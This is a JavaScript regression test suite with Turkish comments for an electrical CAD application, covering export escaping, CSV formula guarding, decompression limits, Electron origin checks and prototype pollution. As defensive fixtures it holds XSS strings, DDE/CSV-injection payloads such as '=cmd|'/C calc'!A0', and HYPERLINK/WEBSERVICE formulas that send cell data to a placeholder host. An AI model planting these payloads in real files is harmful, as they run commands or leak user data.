// r6-guvenlik: güvenlik gözden geçirmesinin gerileme sınamaları. docs/features/guvenlik-sertlestirme.md
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { createRequire } from 'node:module';
import { fileURLToPath } from 'node:url';
import { zipSync, deflateSync, strToU8 } from 'three/examples/jsm/libs/fflate.module.js';
import { csvSafe, csvUnguard, isFormulaRisk } from '../src/csvsafe.js';
import { inflateLimited } from '../src/inflatesafe.js';
import { toCsv as xToCsv, parseCsv as xParseCsv } from '../src/xlsx.js';
import { toCsv as pToCsv, parseCsv as pParseCsv } from '../src/prices.js';
import { toTsv, parseTsv } from '../src/ui/grid.js';
import { tccSvg } from '../src/selectivity.js';
import { exportSvg } from '../src/exporters.js';
import { CadDocument } from '../src/document.js';
import { decodeVcad } from '../src/vcadfile.js';

const require = createRequire(import.meta.url);
const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const sec = require('../electron/security.cjs');
const plat = require('../electron/platform.cjs');
const HOSTILE = '"/><img src=x onerror=alert(1)><script>alert(1)</script>';
const noMarkup = (svg) => { assert.doesNotMatch(svg, /<img|<script|<b\b/i); assert.doesNotMatch(svg, /"[^"<>]*"\s*\/>\s*<img/i); };

test('TCC grafiği: cihaz etiketi ve rengi işaretleme olarak girmez (panelde innerHTML, dosyada SVG)', () => {
  for (const dev of [{ kind: 'mcb', curve: 'C', In: 16 }, { kind: 'mccb', In: 250 }]) {
    const svg = tccSvg([{ dev, label: 'F1 ' + HOSTILE, color: '#ff0000' + HOSTILE }], { Ik: 6000 });
    noMarkup(svg);
    assert.match(svg, /F1 &quot;\/&gt;&lt;img/);
  }
});

test('SVG dışa aktarma: .vcad içindeki katman adı, katman rengi, varlık rengi ve metin işaretleme olmaz', () => {
  const doc = new CadDocument();
  doc.loadNative({ format: 'voltcad', version: 2, units: 4,
    layers: [{ name: 'A' + HOSTILE, color: '#ff0000' + HOSTILE }],
    entities: [
      { type: 'LINE', layer: 'A' + HOSTILE, p1: [0, 0], p2: [10, 0], start: { x: 0, y: 0 }, end: { x: 10, y: 0 }, startPoint: { x: 0, y: 0 }, endPoint: { x: 10, y: 0 } },
      { type: 'LINE', layer: '0', color: 'red' + HOSTILE, start: { x: 0, y: 1 }, end: { x: 10, y: 0 }, startPoint: { x: 0, y: 1 }, endPoint: { x: 10, y: 0 } },
      { type: 'TEXT', layer: '0', text: 'T' + HOSTILE, startPoint: { x: 0, y: 0 }, textHeight: 2 },
    ] });
  // yükleyici rengi süzse bile dışa aktarıcı kendi başına güvenli olmalı
  for (const L of doc.layers.values()) L.color = '#ff0000' + HOSTILE;
  for (const it of doc.items.values()) for (const p of it.prims) { if (p.t !== 'text') p.color = 'red' + HOSTILE; else p.wf = '0.5) ' + HOSTILE; }
  const svg = exportSvg(doc);
  assert.match(svg, /<path /);
  assert.match(svg, /<text /);
  noMarkup(svg);
});

const RISKY = ['=HYPERLINK("http://x/?"&A1;"tıkla")', "=cmd|'/C calc'!A0", '@SUM(1+1)*2', '+WEBSERVICE("http://x")', '-2+3+cmd|\' /C calc\'!A0', '\t=IMPORTXML(A1)', "='\\\\sunucu\\pay\\[a.xlsx]S'!A1", '=1+WEBSERVICE ("x")'];
const LEGIT = ['-5,2', '+24V', '+24V (DC)', '-Q1', '-Q1(ana)', '=A1+B2-K1', '-X1:3', '=+-', '@ofis', 'F(1)', 'a|b', '-Q1 dikkat!', '+/-10%', "'tırnak", ''];
test('CSV formül koruması: tehlikeli metin etkisizleşir, elektrik etiketleri ve sayılar aynen kalır', () => {
  for (const s of RISKY) { assert.equal(csvSafe(s), "'" + s, s); assert.equal(csvUnguard(csvSafe(s)), s); }
  for (const s of LEGIT) { assert.equal(csvSafe(s), s); assert.equal(csvUnguard(s), s); }
  assert.equal(csvSafe(-5), '-5');
  assert.equal(csvSafe(null), '');
  const long = '=' + ' '.repeat(200000) + 'a'.repeat(200000);
  const t0 = Date.now(); isFormulaRisk(long); assert.ok(Date.now() - t0 < 2000, 'karesel süre yok');
});
test('CSV / TSV yazıcıları korur, kendi okuyucularımız özgün metni geri verir', () => {
  const rows = [['ad', 'x'], ...RISKY.map((s) => [s, '1'])];
  for (const [w, r] of [[xToCsv, (s) => xParseCsv(s, ';')], [pToCsv, (s) => pParseCsv(s, ';')], [toTsv, parseTsv]]) {
    const txt = w(rows);
    assert.ok(txt.includes("'=cmd|"));
    assert.deepEqual(r(txt).map((x) => x[0]), rows.map((x) => x[0]));
  }
});
test('Kaynak denetimi: her elle yazılmış CSV hücresi csvSafe kullanır', () => {
  const bad = [];
  (function walk(d) {
    for (const e of fs.readdirSync(d, { withFileTypes: true })) {
      const p = path.join(d, e.name);
      if (e.isDirectory()) { if (e.name !== 'locales') walk(p); continue; }
      if (!e.name.endsWith('.js')) continue;
      fs.readFileSync(p, 'utf8').split('\n').forEach((l, i) => { if (/String\(\w+( \?\? '')?\)\.replace\(\/"\/g, '""'\)/.test(l)) bad.push(`${path.relative(ROOT, p)}:${i + 1}`); });
    }
  })(path.join(ROOT, 'src'));
  assert.deepEqual(bad, []);
});

test('Sınırlı deflate: sınırın üstü reddedilir, altı aynen açılır', () => {
  const big = deflateSync(new Uint8Array(40 * 1024 * 1024));
  assert.throws(() => inflateLimited(big, 1024 * 1024), /inflate-limit/);
  const src = new Uint8Array(3e6).map((_, i) => (i * 31) ^ (i >> 7));
  const z = deflateSync(src);
  assert.deepEqual(Buffer.compare(Buffer.from(inflateLimited(z, src.length)), Buffer.from(src)), 0);
  assert.throws(() => inflateLimited(z, src.length - 1), /inflate-limit/);
});
test('.vcad: aynı ağ girdisine binlerce başvuru belleği çoğaltmaz', () => {
  const N = 3000, one = 256 * 1024; // çoğalsaydı ~1 GB dizgi
  const zip = zipSync({ 'project.json': strToU8(JSON.stringify({ format: 'voltcad', version: 2, entities: Array.from({ length: N }, () => ({ type: 'VSOLID', mesh: 'vcad-mesh:mesh/1.vcm', brep: 'vcad-brep:brep/1.brep#bin' })) })), 'mesh/1.vcm': new Uint8Array(one).fill(7), 'brep/1.brep': new Uint8Array(one).fill(9) });
  const h0 = process.memoryUsage().heapUsed;
  const { obj } = decodeVcad(zip);
  assert.equal(obj.entities.length, N);
  assert.ok(obj.entities[N - 1].mesh.startsWith('vcm1:'));
  assert.ok(obj.entities[N - 1].brep.startsWith('ocb1:'));
  assert.ok(process.memoryUsage().heapUsed - h0 < 200 * 1024 * 1024);
});

test('Electron: yazım denetimi sözlüğü indirilmez, WebRTC doğrudan UDP kapalı, tek köken app://local', () => {
  let on = true, pol = null;
  assert.equal(sec.disableSpellcheck({ setSpellCheckerEnabled: (v) => { on = v; } }), true);
  assert.equal(on, false);
  sec.lockWebContents({ on() {}, setWindowOpenHandler() {}, setWebRTCIPHandlingPolicy: (p) => { pol = p; } });
  assert.equal(pol, 'disable_non_proxied_udp');
  const main = fs.readFileSync(path.join(ROOT, 'electron/main.cjs'), 'utf8'), plot = fs.readFileSync(path.join(ROOT, 'electron/ipc/plot.cjs'), 'utf8');
  for (const src of [main, plot]) for (const m of src.matchAll(/webPreferences: \{([^}]*)\}/g)) assert.match(m[1], /spellcheck: false/);
  assert.match(main, /sec\.disableSpellcheck\(session\.defaultSession\)/);
  assert.ok(plat.resolveAppPath('/d', 'app://local/index.html', 'linux'));
  for (const u of ['app://baska/index.html', 'app://local.evil/index.html', 'file:///index.html', 'app://local:8080/index.html']) assert.equal(plat.resolveAppPath('/d', u, 'linux'), null, u);
});
test('Aydınlatma varsayılan tablosu: JSON\'daki __proto__ / constructor anahtarı sonuca karışmaz', async () => {
  const { defaultsTable } = await import('../src/light/energy.js');
  const r = defaultsTable(JSON.parse('{"__proto__":{"kirli":1},"constructor":{"prototype":{"kirli":1}},"yeni":2}'));
  assert.equal(r.kirli, undefined);
  assert.equal(r.yeni, 2);
  assert.equal(r.constructor, Object);
  assert.equal({}.kirli, undefined);
});

// ---------------------------------------------------------------- bağımsız inceleme (r6)
test('CSV koruması kayıpsız: özgün metin kesme işaretiyle başlasa da gidiş dönüşte değişmez', () => {
  for (const s of ["'=F(1)", "''=SUM(A1)", "'''-cmd|x", "'@SUM(1)", "'tırnak", "''", "'"]) {
    assert.equal(csvUnguard(csvSafe(s)), s, s);
    assert.deepEqual(parseTsv(toTsv([['a', s]])), [['a', s]], s);
    assert.deepEqual(xParseCsv(xToCsv([['a', s]]), ';'), [['a', s]], s);
  }
  assert.equal(csvUnguard("'=F(1)"), '=F(1)'); // önekli hücre
});
test('CSV koruması: LibreOffice dış dosya başvurusu ve tam genişlikte parantez', () => {
  for (const s of ["='file:///C:/gizli.ods'#$S.A1", "='a.ods'#S.A1", '=WEBSERVICE\uff08"x"\uff09', '=A1&"http://x"']) assert.equal(csvSafe(s), "'" + s, s);
});
test('Seçicilik tablosu: korunan cihaz adı kendi okuyucusunda özgün haline döner', async () => {
  const { selectivityCsv, parseCsv } = await import('../src/tcc/tables.js');
  const up = '-Q1 Giriş (ana)';
  const txt = selectivityCsv([{ up, down: '-F1', Is_kA: 4.5, total: false, backup_kA: null, source: '', date: '' }]);
  assert.ok(txt.includes("'" + up));
  assert.equal(parseCsv(txt).rows[1][0], up);
});
test('UGR / parıltı CSV başlığı: fotometri dosyasından gelen ad formül olmaz, hücreyi bölmez', async () => {
  const { luminanceTableCsv, ugrTableCsv } = await import('../src/light/glare.js');
  const title = '=HYPERLINK("http://x";"a")';
  const lt = luminanceTableCsv({ C: [0], gamma: [65], L: [[1]], max: 1, maxAt: null, limitFrom: 65, limit: null, over: 0 }, { title });
  const ut = ugrTableCsv({ S: 0.25, norm: 1000, actual: 1000, correction: 0, refl: [], rooms: [], cross: [], end: [], axis: null }, { title });
  for (const csv of [lt, ut]) {
    assert.ok(csv.slice(1).startsWith('"\'=HYPERLINK(""http'), csv.slice(0, 40));
    assert.equal(xParseCsv(csv, ';')[0][0], title);
  }
});
test('.vcad: aynı görüntüye farklı MIME ile binlerce başvuru belleği çoğaltmaz', () => {
  const N = 2000, one = 512 * 1024; // çoğalsaydı ~1,3 GB dizgi
  const zip = zipSync({ 'project.json': strToU8(JSON.stringify({ format: 'voltcad', version: 2, entities: Array.from({ length: N }, (_, i) => ({ type: 'IMAGE', _src: `vcad-media:media/1.png#image/x${i}` })) })), 'media/1.png': new Uint8Array(one).fill(7) });
  const h0 = process.memoryUsage().heapUsed;
  const { obj, media } = decodeVcad(zip);
  assert.equal(media, N);
  assert.ok(obj.entities[N - 1]._src.startsWith(`data:image/x${N - 1};base64,Bwc`));
  assert.ok(process.memoryUsage().heapUsed - h0 < 200 * 1024 * 1024);
});
test('gzip akışı sınırlı: sürüm geçmişi, bulut zarfı ve OCCT paketi sınırsız açılmaz', async () => {
  const { decompressLimited, STREAM_LIMITS } = await import('../src/streamlimit.js');
  const { gzipSync } = await import('node:zlib');
  const z = gzipSync(Buffer.alloc(8 * 1024 * 1024, 65));
  assert.equal((await decompressLimited(z, 'gzip', 8 * 1024 * 1024)).length, 8 * 1024 * 1024);
  await assert.rejects(decompressLimited(z, 'gzip', 8 * 1024 * 1024 - 1), /inflate-limit/);
  await assert.rejects(decompressLimited(z.subarray(0, z.length - 20), 'gzip'));
  assert.ok(STREAM_LIMITS.data >= 512 * 1024 * 1024);
  for (const f of ['src/histstore.js', 'src/cloud/crypto.js', 'src/brep/fetcher.js']) assert.doesNotMatch(fs.readFileSync(path.join(ROOT, f), 'utf8'), /(?:streamBytes\([^)]*|pipeThrough\(new )(?:globalThis\.)?(?:DecompressionStream|DS)/, f);
});

// ---------------------------------------------------------------- ikinci bağımsız inceleme (r6)
test('Değişim dosyaları (ATTOUT, SCADA): cihaz açıklaması değişmeden yazılır, formül / DDE yine etkisizleşir, gidiş dönüş kayıpsız', async () => {
  const { csvSafeData } = await import('../src/csvsafe.js');
  const { scadaCsv } = await import('../src/plc.js');
  const { exportTsv, BUILTIN_PROFILES } = await import('../src/xlsprofile.js');
  const label = ['-M1 Pompa (yedek)', '=A1+B2-K1 Kontaktör (24V DC)', '-M1 - Fan (2. kademe)', '+24V besleme (S7)'];
  for (const s of label) { assert.equal(csvSafeData(s), s); assert.notEqual(csvSafe(s), s, 'Excel CSV kuralı geniş kalır'); }
  const evil = ['=HYPERLINK("http://x";"a")', '=WEBSERVICE(B1&C1)', '=1+WEBSERVICE ("x")', "=cmd|'/C calc'!A0", "='a.ods'#S.A1", '@SUM(1)', '=A1 INDIRECT(B1)', '=F (G(1))'];
  for (const s of evil) assert.equal(csvSafeData(s), "'" + s, s);
  for (const s of [...label, ...evil, ...RISKY, ...LEGIT, "'=A1 Pompa (x)", "''-M1 Pompa (x)", "'"]) assert.deepEqual(parseTsv(toTsv([['a', s]], csvSafeData)), [['a', s]], s);
  const t0 = Date.now();
  for (const s of ['=' + 'a ('.repeat(1e5), '=' + 'a'.repeat(3e5), '=a' + ' '.repeat(3e5)]) csvSafeData(s);
  assert.ok(Date.now() - t0 < 2000, 'karesel süre yok');
  // gerçek yazıcılar
  const row = { symbol: 'M1', address: '%I0.0', dataType: 'BOOL', comment: label[0], device: '-M1', dir: 'I', kind: 'DI' };
  const sc = scadaCsv({ stations: [] }, [row, { ...row, comment: evil[0] }], { all: true });
  assert.ok(sc.includes(',-M1 Pompa (yedek),'), sc);
  assert.ok(sc.includes(',"\'=HYPERLINK('), sc);
  const col = { key: 'ACIKLAMA', label: 'ACIKLAMA', xh: 'ACIKLAMA', type: 'text' };
  const src = { columns: [col], rows: [{ key: 'k', cells: { ACIKLAMA: label[1] } }], get: (r, c) => r.cells[c.key ?? c], value: (r, c) => r.cells[c.key ?? c] };
  const tsv = exportTsv(src, { ...BUILTIN_PROFILES[0], columns: null }, { value: (r) => r.cells.ACIKLAMA });
  assert.ok(tsv.includes('=A1+B2-K1') && !tsv.includes("'=A1"), tsv);
});
test('Harmonik ağ CSV: bara / dal adı sütunları bölmez ve formül olmaz', async () => {
  const { harmflowCsv } = await import('../src/net/harmreport.js');
  const nm = '=HYPERLINK("http://x";"a")', nm2 = 'ADP; "zemin"';
  const bus = { id: 'P:1', name: nm, Un: 400, THDv: 2, worst: { h: 5, pct: 1 }, lim: { thd: 8 }, okThd: true, badV: [], pct: { 5: 1 } };
  const S = { buses: [bus], branches: [{ id: 'L1', name: nm2, I1: 10, Ihrms: 1, Irms: 10, THDi: 10, K: 1, IN: 0, Ih: { 5: 1 } }], orders: [5] };
  const csv = harmflowCsv(S), rows = xParseCsv(csv, ';');
  assert.ok(csv.includes('"\'=HYPERLINK('));
  assert.equal(rows[1][2], nm);
  assert.equal(rows[1].length, 9);
  assert.equal(rows[3][2], nm2);
  assert.equal(rows[3].length, 9);
  assert.deepEqual(rows[4], ['h', nm + ' Vh %', nm2 + ' Ih A']);
});
test('SVG dışa aktarma: metindeki denetim karakteri SVG dosyasını geçersiz XML yapmaz', () => {
  const doc = new CadDocument();
  doc.loadNative({ format: 'voltcad', version: 2, units: 4, layers: [{ name: 'A\u0001' }], entities: [{ type: 'TEXT', layer: 'A\u0001', text: 'Q1\u0002 \u000bana', startPoint: { x: 0, y: 0 }, textHeight: 2 }] });
  const svg = exportSvg(doc);
  assert.match(svg, /<text /);
  assert.doesNotMatch(svg, /[\u0000-\u0008\u000b\u000c\u000e-\u001f]/);
});
test('CSV Excel\'de açılıp XLSX kaydedilince koruma öneki çizime yazılmaz; gerçek kesme işareti korunur', async () => {
  const { diffTable } = await import('../src/xlsprofile.js');
  const { writeXlsx, readWorkbook } = await import('../src/xlsx.js');
  const vals = ['-M1 Pompa (yedek)', "'=F(1)", '-Q1 Fan (ana)'];
  const src = { editable: true, match: [['ad']], columns: [{ key: 'ad', label: 'ad', readOnly: true }, { key: 'acik', label: 'acik' }], rows: vals.map((v, i) => ({ key: i, ad: `-P${i} Pano (ana)`, acik: v })) };
  const cells = [['ad', 'acik'], ...src.rows.map((r) => [csvSafe(r.ad), r.acik === "'=F(1)" ? r.acik : csvSafe(r.acik)])]; // Excel CSV'deki ' işaretini metin sayar
  cells[3][1] = "'-Q1 Fan (yeni)";
  const d = diffTable(src, readWorkbook(writeXlsx([{ name: 'V', rows: cells }])).sheets[0].rows);
  assert.equal(d.matched, 3);
  assert.equal(d.readOnlyChanged, 0);
  assert.deepEqual(d.edits.map((e) => [e.key, e.value]), [[2, '-Q1 Fan (yeni)']]);
});
test('XLSX içe aktarma: koruma önekli hücre birden çok sütunlu eşleme anahtarında da bulunur', async () => {
  const { diffTable } = await import('../src/xlsprofile.js');
  const src = { editable: true, match: [['pano', 'devre']], columns: [{ key: 'pano', label: 'pano', readOnly: true }, { key: 'devre', label: 'devre', readOnly: true }, { key: 'a', label: 'a' }],
    rows: [{ key: 1, pano: '-P1 Pano (ana)', devre: 'F1', a: 'x' }, { key: 2, pano: '-P1 Pano (ana)', devre: 'F2', a: 'y' }] };
  const d = diffTable(src, [['pano', 'devre', 'a'], [csvSafe('-P1 Pano (ana)'), 'F2', 'z'], [csvSafe('-P1 Pano (ana)'), 'F1', 'x']]);
  assert.equal(d.matched, 2);
  assert.deepEqual(d.edits.map((e) => [e.key, e.value]), [[2, 'z']]);
});

// ---------------------------------------------------------------- üçüncü bağımsız inceleme (r6)
test('Değişim dosyaları: ad ile ayraç arasında boşluk olan ağ işlevi de etkisizleşir, cihaz açıklaması değişmez', async () => {
  const { csvSafeData } = await import('../src/csvsafe.js');
  for (const s of ['=WEBSERVICE (A1)', '=HYPERLINK (A1;B1)', '=_xlfn.WEBSERVICE (A1)', '=1+(webservice  (A1))', '=IMPORTXML (A1;B1)', '=WEBHİZMETİ (A1)', '=KÖPRÜ (A1)', '=SERVIZIO.WEB (A1)']) {
    assert.equal(csvSafeData(s), "'" + s, s);
    assert.equal(csvUnguard(csvSafeData(s)), s);
  }
  for (const s of ['-B1 RTD (Pt100)', '-M1 Pompa (S7)', '+Besleme (A1)', 'KÖPRÜ (A1)', '-T1 Doğrultma köprüsü (B6)']) assert.equal(csvSafeData(s), s, s);
  const t0 = Date.now(); csvSafeData('=WEBSERVICE' + ' '.repeat(3e5)); csvSafeData('=' + 'WEBSERVICE '.repeat(3e4)); assert.ok(Date.now() - t0 < 2000);
});
